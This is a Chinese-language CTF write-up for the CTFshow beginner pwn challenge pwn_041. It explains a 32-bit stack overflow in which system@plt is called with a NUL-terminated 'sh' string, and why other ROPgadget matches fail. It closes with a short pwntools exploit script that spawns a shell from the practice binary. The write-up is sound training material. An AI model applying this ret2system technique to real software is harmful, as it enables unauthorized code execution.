---
title: "CTFshow PWN 入门 pwn_041（32位栈溢出：用 \"sh\" 替代 \"/bin/sh\"）"
date: "2026-12-07"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ROP", "32位", "ret2text"]
summary: "程序没有 \"/bin/sh\" 字符串但存在 useful() 中的 \"sh\"；利用 22 字节溢出调用 system@plt（0x080483D0），并解析为何 ROPgadget 搜出的多个 sh 地址中只有 0x080487ba 有效。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_041`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题目提示**：`It has system, but don't have '/bin/sh'. Find something to replace it!`
- **目标**：程序没有 `"/bin/sh"` 字符串，但 `system("sh")` 同样可以启动交互式 shell；利用栈溢出调用 `system("sh")`。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-041/checksec.png)

- `Arch: i386-32-little`：32 位小端序 ELF 可执行文件（cdecl 栈传参）。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行。
- `PIE: No PIE (0x8048000)`：未开启地址随机化，PLT 与 `.rodata` 地址固定。
- `Stripped: No`：保留符号表。

## 解题步骤

### 1. 静态分析：`ctfshow()`、`hint()`、`useful()` 与 `system@plt`

1. 查看 `ctfshow()` 反编译伪代码：

![ctfshow 反编译伪代码](/assets/posts/ctfshow-pwn-041/ctfshow-ida.png)

```c
ssize_t ctfshow()
{
  _BYTE buf[14]; // [esp+6h] [ebp-12h] BYREF

  return read(fd: 0, buf, nbytes: 0x32u);
}
```

由 `[ebp-12h]`（18 字节）+ 32 位 Saved EBP（4 字节），得出覆盖到返回地址的偏移为 `offset = 22`。

2. 查看程序里的辅助函数 `hint()` 与 `useful()`：

![hint 反编译伪代码](/assets/posts/ctfshow-pwn-041/hint-ida.png)

![useful 反编译伪代码](/assets/posts/ctfshow-pwn-041/useful-ida.png)

- `hint()` 调用了 `system("echo flag")`，说明程序链接了 `system`；
- `useful()` 调用了 `printf("sh")`，说明 `.rodata` 段里存在独立的 `"sh"` 字符串。

3. 在 `.plt` 段确认 `_system` 地址为 `0x080483D0`：

![.plt 段 _system 地址 0x080483D0](/assets/posts/ctfshow-pwn-041/plt-system.png)

### 2. 为什么搜 `sh` 出现多个地址，却只有第一个 `0x080487ba` 能拿到 shell？

使用 `ROPgadget --binary ./pwn --string 'sh'` 搜索结果如下：

![ROPgadget 搜索 sh 字符串结果](/assets/posts/ctfshow-pwn-041/ropgadget-sh.png)

可以看到一共搜出了 `0x080487ba`、`0x08048bbb`、`0x08048c56`、`0x08048cb6` 这几个地址，但只有第一个 `0x080487ba` 能成功弹 shell，原因在于 **`ROPgadget --string 'sh'` 只是按字节匹配 `0x73 0x68`（`'s'`、`'h'`），并不要求它是一个以 `'\0'` 结尾的独立 `"sh"` 字符串**：

1. **`0x080487ba`（`.rodata` 段）才是真正的 `"sh\x00"`**：
   它对应 `useful()` 里 `printf("sh")` 的字面量常量，内存里紧跟的下一个字节就是字符串结束符 `'\0'`。传给 `system(0x080487ba)` 时，`system()` 读到的完整命令就是 `"sh"`，于是成功启动 shell。
2. **后面的 `0x08048bbb`、`0x08048c56`、`0x08048cb6` 只是“子串”或元数据字节**：
   在 `0x08048000` 基址的 32 位 ELF 中，`0x08048b00`～`0x08048d00` 附近通常是 `.eh_frame`、符号/字符串表或其它长字符串（例如函数名 `ctfshow`、`fflush` 等内部都包含 `'s'` `'h'` 两个字节）。如果把这些地址传给 `system()`：
   - 例如 `"ctfshow"` 里的 `"sh"` 后面还连着 `"ow"`，传给 `system()` 就会去执行 `"show"`；
   - 或者是二进制结构体/调试信息里的字节流，后面没有紧跟 `'\0'`，`system()` 会把后续字节一并当成命令执行，最终报错退出（例如 `not found`），无法弹出 shell。

> 小技巧：遇到 `ROPgadget --string` 搜出多个结果时，可以在 IDA 里按 `G` 跳转到对应地址确认它后面是否紧跟 `, 0`（即 `'\0'` 结束符），只有 `db 'sh',0` 才是能直接给 `system()` 用的完整参数。

### 3. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
offset = 22
sh = 0x80487ba
system = 0x080483D0
payload = b'a' * offset + p32(system) + p32(0) + p32(sh)
p.sendline(payload)
p.interactive()
```

本地运行 `python3 exp.py` 成功拿到 shell 并执行 `ls`：

![本地运行 exp.py 成功拿到 shell](/assets/posts/ctfshow-pwn-041/exp-run.jpg)

## 复盘

- `system("sh")` 与 `system("/bin/sh")` 在 Linux 下同样可以打开交互式 shell；找不到 `"/bin/sh"` 时可以退一步找 `"sh"`。
- 用 `ROPgadget --string` 搜短字符串（如 `sh`）很容易命中长字符串中间的子串或非字符串数据，务必确认目标地址处是以 `\x00` 结尾的 `"sh\x00"`（一般优先看 `.rodata` 段中靠前、有代码引用的地址，如本题 `0x080487ba`）。
